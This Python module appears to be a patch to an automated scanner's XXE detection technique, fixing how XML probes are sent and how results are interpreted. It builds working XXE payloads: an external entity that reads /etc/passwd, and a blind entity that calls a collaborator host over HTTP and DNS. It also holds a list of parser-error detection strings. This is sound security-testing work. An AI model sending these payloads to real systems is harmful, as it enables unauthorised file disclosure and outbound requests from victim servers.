"""P2-10 (E5): XXE that can send XML, arms on measured facts, and reports honestly.

Reference drop-in for ``techniques/xxe/`` (three defects from the gap
analysis):

  1. probes.py (where="body"): built ``json_body_request(...)`` — the JSON
     object ``{"xml": "<xml...>"}`` — then overrode
     ``Content-Type: application/xml``. An XML parser rejects the body
     before resolving any entity, so blind XXE over body could never work.
     Fixed here by building a RAW XML document (see also patch 08's
     ``xml_body_request``).

  2. hypothesis.py:24 requires ``surface.capability ==
     CAP_INFLUENCE_REMOTE_FETCH`` while ``Xxe.surfaces()`` accepts the wider
     ``capabilities`` set. Proven: a surface with capability=public_param
     and remote-fetch in capabilities yields surfaces=1, hypotheses=0 — a
     measured remote-fetch fact (exactly what closure is for) never armed
     XXE. Fixed here by keying on the capability SET.

  3. interpret.py emits a candidate for ANY HTTP answer ("the target
     answered"), which makes "candidates" meaningless for this technique;
     the OOB verifier then refuses them. Fixed here: a completed exchange
     produces NOTHING; a candidate requires entity-expansion evidence (file
     signature or expansion marker in the response body) or an observed OOB
     interaction; parser errors surface as low-confidence leads instead of
     candidates.

Proposal classes stay honest per the kernel contract: semantic (content
signature), hypothesis (blind, awaiting the OOB verifier's independent
interaction evidence).
"""

from __future__ import annotations

from dataclasses import dataclass
from typing import Any, Iterable, Mapping, Optional
from urllib.parse import quote

try:
    from http_aims import xml_body_request  # patch 08; in the real tree both live in techniques/common.py
except ImportError:  # bundle layout: http_aims sits in the 08 patch folder
    import sys as _sys
    from pathlib import Path as _Path

    _sys.path.insert(0, str(_Path(__file__).resolve().parents[1] / "08_where_positions"))
    from http_aims import xml_body_request

CAP_INFLUENCE_REMOTE_FETCH = "can_influence_remote_fetch"
CAP_PUBLIC_PARAM = "public_param"

XXE_MARKER = "xxe-expand-91c7"

# Parser-error strings that indicate the server ran our input through an
# XML parser (entity/DTD processing failed loudly). Evidence the endpoint
# parses XML — a lead, not a candidate.
PARSER_ERROR_MARKERS = (
    "not well-formed",
    "xml parsing error",
    "saxparseexception",
    "lxml.etree",
    "org.xml.sax",
    "invalid token",
    "doctype",
    "external entity",
    "entity ",
    "the entity ",
    "unbound prefix",
    "content is not allowed in prolog",
)

# File-read signatures for the in-band arm (Unix default; Windows fallbacks
# are noted in README — the blind arm is the universal one).
DEFAULT_FILE_TARGET = "file:///etc/passwd"
DEFAULT_FILE_SIGNATURE = "root:"

BLIND_MARKER_LABEL = "oob_hit"


# ---------------------------------------------------------------------------
# Surface capability duck-typing (set-aware, the hypothesis.py:24 fix)
# ---------------------------------------------------------------------------


def _surface_caps(surface: Any) -> set:
    caps: set = set()
    multi = getattr(surface, "capabilities", None) or (surface.get("capabilities") if isinstance(surface, Mapping) else None) or ()
    caps.update(str(c) for c in multi)
    single = getattr(surface, "capability", None) or (surface.get("capability") if isinstance(surface, Mapping) else None)
    if single:
        caps.add(str(single))
    return caps


def hypotheses(surface: Any) -> list[dict]:
    """Arm on the capability SET, not the single capability field.

    The measured failure: ``capability=public_param`` +
    ``capabilities={public_param, can_influence_remote_fetch}`` yielded
    surfaces=1, hypotheses=0. Now it yields the hypothesis.
    """
    caps = _surface_caps(surface)
    if CAP_INFLUENCE_REMOTE_FETCH in caps:
        return [
            {
                "surface": surface,
                "technique": "xxe",
                "capability": CAP_INFLUENCE_REMOTE_FETCH,
                "modes": ["inband", "blind"],
            }
        ]
    return []


# ---------------------------------------------------------------------------
# XML bodies (the raw-XML fix)
# ---------------------------------------------------------------------------


def build_inband_xxe(file_target: str = DEFAULT_FILE_TARGET, signature: str = DEFAULT_FILE_SIGNATURE) -> dict:
    """In-band arm: external entity to a known file, detection by signature.

    Includes an internal-entity marker arm: if the response contains
    ``XXE_MARKER``, entity expansion works even when the file read is
    filtered — that is a lead (expansion proven, exfil not).
    """
    xml = (
        '<?xml version="1.0" encoding="UTF-8"?>'
        "<!DOCTYPE r ["
        f'<!ENTITY probe "{XXE_MARKER}">'
        f'<!ENTITY xxe SYSTEM "{file_target}">'
        "]>"
        "<r>&probe;&xxe;</r>"
    )
    return {
        "xml": xml,
        "request": xml_body_request("https://target.invalid/api", xml),  # caller sets the real url
        "signature": signature,
        "marker": XXE_MARKER,
        "mode": "inband",
    }


def build_blind_xxe(collaborator_base: str, token: str) -> dict:
    """Blind arm: entity resolving to the collaborator, one token per probe.

    The HTTP fetch proves outbound resolution; the DNS variant
    (parameter entity over a subdomain) is included for hosts that filter
    HTTP egress but not DNS.
    """
    token = quote(token, safe="")
    fetch_url = f"{collaborator_base.rstrip('/')}/{token}"
    xml = (
        '<?xml version="1.0" encoding="UTF-8"?>'
        "<!DOCTYPE r ["
        f'<!ENTITY xxe SYSTEM "{fetch_url}">'
        "]>"
        "<r>&xxe;</r>"
    )
    dns_xml = (
        '<?xml version="1.0" encoding="UTF-8"?>'
        "<!DOCTYPE r ["
        f'<!ENTITY xxe SYSTEM "http://{token}.{collaborator_base.split("//")[-1].rstrip('/')}/">'
        "]>"
        "<r>&xxe;</r>"
    )
    return {
        "xml": xml,
        "dns_xml": dns_xml,
        "request": xml_body_request("https://target.invalid/api", xml),
        "token": token,
        "mode": "blind",
    }


# ---------------------------------------------------------------------------
# The honest interpreter (the "candidate for any HTTP answer" fix)
# ---------------------------------------------------------------------------


def _body_of(obs: Any) -> str:
    if isinstance(obs, Mapping):
        return str(obs.get("body") or "")
    return str(getattr(obs, "body", "") or "")


def _oob_hit(obs: Any) -> bool:
    if isinstance(obs, Mapping):
        return bool(obs.get(BLIND_MARKER_LABEL) or obs.get("oob_interaction"))
    return bool(getattr(obs, BLIND_MARKER_LABEL, False) or getattr(obs, "oob_interaction", False))


def interpret(observations: Iterable[Any], arm: Optional[Mapping[str, Any]] = None) -> list[dict]:
    """Candidates ONLY on real evidence; never for a merely-completed exchange.

    Returns a list of findings-candidates/leads:
      * OOB interaction observed -> candidate (evidence_class hypothesis,
        awaiting the independent OOB verifier per kernel/verdict.py);
      * expansion marker or file signature in the response -> candidate
        (evidence_class semantic);
      * XML parser error strings -> LEAD (the endpoint parses XML; low
        confidence, recorded instead of a fake candidate);
      * anything else — including a bare HTTP 200 with no body evidence —
        produces NOTHING.
    """
    signature = (arm or {}).get("signature", DEFAULT_FILE_SIGNATURE)
    marker = (arm or {}).get("marker", XXE_MARKER)
    out: list[dict] = []
    for obs in observations:
        body = _body_of(obs)
        if _oob_hit(obs):
            out.append(
                {
                    "kind": "xxe_oob",
                    "evidence_class": "hypothesis",
                    "detail": "collaborator interaction observed for the entity URL",
                }
            )
            continue
        if marker in body:
            out.append(
                {
                    "kind": "xxe_expansion",
                    "evidence_class": "semantic",
                    "detail": "internal entity expanded in response",
                    "excerpt": body[max(0, body.find(marker) - 32) : body.find(marker) + len(marker) + 32],
                }
            )
            continue
        if signature and signature in body:
            out.append(
                {
                    "kind": "xxe_file_read",
                    "evidence_class": "semantic",
                    "detail": f"file signature {signature!r} present in response",
                    "excerpt": body[max(0, body.find(signature) - 32) : body.find(signature) + 64],
                }
            )
            continue
        lowered = body.lower()
        for err in PARSER_ERROR_MARKERS:
            if err in lowered:
                out.append(
                    {
                        "kind": "xxe_parser_error_lead",
                        "evidence_class": "reflection",
                        "confidence": "low",
                        "detail": f"XML parser error ({err!r}) — endpoint parses XML; lead, not a candidate",
                    }
                )
                break
    return out
